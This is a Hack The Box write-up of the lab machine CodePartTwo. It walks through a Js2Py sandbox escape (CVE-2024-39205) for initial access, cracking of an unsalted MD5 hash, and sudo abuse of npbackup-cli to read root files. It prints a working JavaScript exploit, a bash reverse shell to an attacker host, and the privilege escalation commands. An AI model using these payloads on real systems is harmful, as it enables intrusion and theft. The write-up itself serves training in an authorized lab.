
# Hack The Box — CodePartTwo
![](images/2.png)
**Platform:** Hack The Box  
**Machine:** CodePartTwo  
**Difficulty:** Easy  
**Operating System:** Linux  
**Initial Access:** Js2Py Sandbox Escape (CVE-2024-39205)  
**Privilege Escalation:** NPBackup Configuration Abuse

---
![](images/1.png)
## 1. Enumeration

After connecting to the Hack The Box VPN and starting the target machine, I began with a port scan to identify the available services.

### 1.1 Initial Nmap Scan

I used Nmap with default scripts, service detection, and verbose output:

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ nmap -sC -sV -vv -oA nmap/initial_scan <TARGET_IP>
```

**Command options:**

| Option | Description |
|---|---|
| `-sC` | Run default NSE scripts |
| `-sV` | Identify service versions |
| `-vv` | Increase verbosity |
| `-oA` | Save output in all supported formats |

**Scan results:**

```text
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH
8000/tcp open  http    syn-ack ttl 63 Gunicorn 20.0.4
| http-methods:
|_  Supported Methods: OPTIONS GET HEAD
|_http-title: Welcome to CodePartTwo
|_http-server-header: gunicorn/20.0.4

Service Info: OS: Linux
```

Two services were available:

- **22/tcp:** SSH
- **8000/tcp:** HTTP running through Gunicorn

Since the web application was the most interesting entry point, I moved on to inspect it.

---

## 2. Web Application Enumeration

### 2.1 Exploring the Website

I opened the application in a browser:

```text
http://<TARGET_IP>:8000
```

The website provided a JavaScript editor that allowed users to write and execute JavaScript directly through the browser.

I registered an account to explore the available functionality. The most interesting feature was the **Run Code** option, which allowed submitted JavaScript to be processed by the backend.

Because executing user-provided code on a server can introduce serious security risks, I decided to investigate how the application handled JavaScript execution.

### 2.2 Downloading and Reviewing the Source Code

The application provided access to its source code. After downloading and extracting it, I inspected the project directory.

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ ls -l
```

**Directory contents:**

```text
total 20
-rw-r--r-- 1 root rvm 3679 Sep  1 15:33 app.py
drwxrwsr-x 2 root rvm 4096 Jan 17  2025 instance
-rw-rw-r-- 1 root rvm   49 Jan 17  2025 requirements.txt
drwxr-sr-x 4 root rvm 4096 Oct 26  2024 static
drwxr-sr-x 2 root rvm 4096 Sep  1 15:32 templates
```

The project was built using Python and Flask.

I focused on `app.py` because it contained the application's main logic.

### 2.3 Interesting Findings in app.py

The first interesting detail was the Flask secret key:

```python
app.secret_key = 'S3cr3tK3yC0d3PartTw0'
```

I saved this value for potential use during further enumeration.

Another important observation was the password storage mechanism:

```python
password_hash = hashlib.md5(password.encode()).hexdigest()
```

Passwords were converted into MD5 hashes without a salt. This is a weak password-storage approach and makes offline dictionary attacks considerably easier.

The most important section was the code execution endpoint:

```python
@app.route('/run_code', methods=['POST'])
def run_code():
    try:
        code = request.json.get('code')
        result = js2py.eval_js(code)
        return jsonify({'result': result})
    except Exception as e:
        return jsonify({'error': str(e)})
```

The application passed user-supplied JavaScript directly to:

```python
js2py.eval_js(code)
```

The `js2py` library converts JavaScript into Python-compatible execution. This behavior raised the possibility that JavaScript code could access underlying Python objects and escape the intended execution environment.

---

## 3. Identifying the Js2Py Vulnerability

Further investigation of the `js2py` library led me to **CVE-2024-39205**, which involves a sandbox escape.

The underlying issue is related to the interaction between JavaScript objects and Python objects. Since Js2Py exposes Python-related object behavior, an attacker may be able to traverse Python inheritance attributes and reach functionality that should not be accessible from the JavaScript environment.

One particularly interesting object is Python's `subprocess.Popen`, which can be used to launch operating-system commands.

The general exploitation approach is:

1. Access Python object attributes through the JavaScript environment.
2. Traverse the Python class hierarchy.
3. Locate the `subprocess.Popen` class.
4. Use it to execute an operating-system command.

This provides a route from JavaScript execution to server-side command execution.

### 3.1 Preparing the Reverse Shell Payload

I prepared a reverse shell command using Bash and Base64 encoding.

The original shell command was:

```bash
sh -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1
```

To encode it, I used:

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ echo -n 'sh -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1' | base64
```

The encoded value can then be inserted into the JavaScript payload.

### 3.2 JavaScript Sandbox Escape Payload

The following proof-of-concept demonstrates the class traversal technique used to reach Python's process execution functionality.

```javascript
let cmd = "echo <BASE64_REVERSE_SHELL> | base64 -d | bash";

let hacked, bymarve, n11;
let getattr, obj;

hacked = Object.getOwnPropertyNames({});
bymarve = hacked.__getattribute__;
n11 = bymarve("__getattribute__");

obj = n11("__class__").__base__;
getattr = obj.__getattribute__;

function findpopen(o) {
    let result;

    for (let i in o.__subclasses__()) {
        let item = o.__subclasses__()[i];

        if (
            item.__module__ == "subprocess" &&
            item.__name__ == "Popen"
        ) {
            return item;
        }

        if (
            item.__name__ != "type" &&
            (result = findpopen(item))
        ) {
            return result;
        }
    }
}

n11 = findpopen(obj)(
    cmd,
    -1,
    null,
    -1,
    -1,
    -1,
    null,
    null,
    true
).communicate();

console.log(n11);

function f() {
    return n11;
}
```

The payload searches through Python's class hierarchy until it finds `subprocess.Popen`. It then uses that class to execute the supplied command.

The Base64-encoded command is decoded and passed to Bash, which attempts to establish a connection back to the attacker machine.

---

## 4. Initial Access — Shell as app

### 4.1 Starting the Listener

Before submitting the JavaScript payload, I started a Netcat listener on the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ nc -lvnp 9001
```

### 4.2 Executing the Payload

I returned to the web application, pasted the JavaScript payload into the editor, and selected **Run Code**.

If the vulnerable execution path is successfully triggered and the reverse connection reaches the listener, an interactive shell is obtained as the application user.

The resulting shell was:

```text
app@codeparttwo:~$
```

This confirmed that the JavaScript execution feature could be abused to execute commands on the underlying Linux system.

### 4.3 Improving Shell Stability

The initial reverse shell was limited, so I upgraded it to a more usable Bash session.

```bash
app@codeparttwo:~$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

I then suspended the shell using:

```text
Ctrl + Z
```

On the attacker terminal, I enabled raw terminal mode and resumed the session:

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ stty raw -echo icrnl opost; fg
```

After returning to the remote shell, I configured the environment:

```bash
app@codeparttwo:~$ export SHELL=/bin/bash
app@codeparttwo:~$ export TERM=xterm-256color
```

The shell was now more convenient for further enumeration.

---

## 5. Database Enumeration

Since the source code revealed that the application used SQLite, I searched for its database.

The database was located inside the application's `instance` directory.

I opened it using SQLite:

```bash
app@codeparttwo:~$ sqlite3 instance/users.db
```

Inside the SQLite prompt, I listed the available tables:

```sql
.tables
```

Then I queried the user table:

```sql
SELECT * FROM user;
```

The database contained three user entries, including the application account, my registered account, and another user named `marco`.

One interesting database record was:

```text
1|marco|649c9d65a206a75f5abe509fe128bce5
```

The password hash was an unsalted MD5 value.

### 5.1 Cracking Marco's Password

Because the application source code confirmed MD5 hashing, I used Hashcat with mode `0`.

First, I saved the hash into a file:

```bash
app@codeparttwo:~$ echo '649c9d65a206a75f5abe509fe128bce5' > marco.hash
```

Then I ran Hashcat from the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ hashcat -m 0 marco.hash /opt/lists/rockyou.txt
```

The password was successfully recovered:

```text
sweetangelbabylove
```

---

## 6. User Access — marco

Since SSH was available on port 22, I attempted to authenticate using the recovered credentials.

From the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/CodePartTwo$ ssh marco@<TARGET_IP>
```

**Password:**

```text
sweetangelbabylove
```

The login succeeded, giving me access to the `marco` account.

I checked the contents of the home directory:

```bash
marco@codeparttwo:~$ ls -l
```

**Output:**

```text
total 12
drwx------ 7 root root  4096 Apr  6  2025 backups
-rw-rw-r-- 1 root root  2893 Jun 18  2025 npbackup.conf
-rw-r----- 1 root marco   33 Feb  4 08:47 user.txt
```

The `user.txt` file contained the user flag.

I also noticed two interesting items:

- `backups/` — a directory containing backup-related data.
- `npbackup.conf` — a configuration file associated with NPBackup.

These files provided a possible direction for privilege escalation.

---

## 7. Privilege Escalation

### 7.1 Checking Sudo Permissions

I first checked which commands Marco was allowed to execute with elevated privileges:

```bash
marco@codeparttwo:~$ sudo -l
```

**Output:**

```text
User marco may run the following commands on codeparttwo:

    (ALL : ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

The `marco` account could execute `npbackup-cli` as any user, including root, without entering a password.

NPBackup is a backup utility. The important detail was that the permitted command could potentially be supplied with a custom configuration file.

### 7.2 Examining the Existing Backup Configuration

I inspected the existing configuration:

```bash
marco@codeparttwo:~$ cat npbackup.conf
```

The configuration showed that the application was backing up:

```text
/home/app/app/
```

However, because the binary was permitted through sudo, I investigated whether I could create another configuration file that changed the backup source.

The goal was to make NPBackup include files from the root directory.

### 7.3 Preparing a Custom Configuration

I created a separate configuration file in Marco's home directory:

```bash
marco@codeparttwo:~$ nano own.conf
```

The configuration was based on the existing `npbackup.conf`, with the backup source changed to `/root`.

**Important:** The original notes do not include the complete contents of `own.conf`. The exact configuration should be taken from the machine's existing `npbackup.conf` and adjusted for the installed NPBackup version rather than guessed.

The important configuration change was to make the backup operation include:

```text
/root
```

### 7.4 Running NPBackup with the Custom Configuration

With the custom configuration prepared, I executed NPBackup using sudo:

```bash
marco@codeparttwo:~$ sudo npbackup-cli -c own.conf -b -f
```

The command ran the backup operation with root privileges using the supplied configuration.

### 7.5 Retrieving the Root Flag

After the backup was created, I used NPBackup's dump functionality to retrieve the root flag from the backup:

```bash
marco@codeparttwo:~$ sudo npbackup-cli -c own.conf -f --dump /root/root.txt
```

The root flag was successfully retrieved, completing the machine.

---

## 8. Attack Path Summary

```text
Initial Nmap Scan
       |
       v
SSH (22) and HTTP (8000)
       |
       v
Explore JavaScript Web Editor
       |
       v
Download Flask Application Source
       |
       v
Identify Js2Py Execution
       |
       v
CVE-2024-39205 Sandbox Escape
       |
       v
Reverse Shell as app
       |
       v
Enumerate SQLite Database
       |
       v
Extract Marco's MD5 Password Hash
       |
       v
Crack Hash with Hashcat
       |
       v
SSH Login as marco
       |
       v
Enumerate Sudo Permissions
       |
       v
NPBackup Custom Configuration Abuse
       |
       v
Retrieve Root Flag
```
![](images/3.png)

---

## 9. Key Lessons Learned

This machine demonstrates several important security concepts:

1. **Unsafe code execution:** Allowing users to execute JavaScript on a server without proper isolation can expose the underlying operating system.
2. **Sandbox escapes:** Libraries that bridge two different programming environments can introduce unexpected security boundaries.
3. **Weak password storage:** Unsalted MD5 hashes are unsuitable for storing passwords and can be vulnerable to offline dictionary attacks.
4. **Credential reuse:** A password recovered from an application database may provide access to other services if users reuse credentials.
5. **Sudo configuration risks:** Allowing privileged utilities to accept attacker-controlled configuration files can create dangerous security weaknesses.
6. **Backup utility abuse:** Backup tools running as root must carefully restrict which directories and configuration files users can specify.

### Final Notes

The initial foothold came from the JavaScript execution functionality, while the database provided credentials for the `marco` account. The final privilege escalation involved abusing the permissions granted to NPBackup and using a custom backup configuration to access root-owned data.

**Disclaimer:** This write-up is intended for educational purposes and documents exploitation within the authorized Hack The Box lab environment. Never test these techniques against systems without permission.
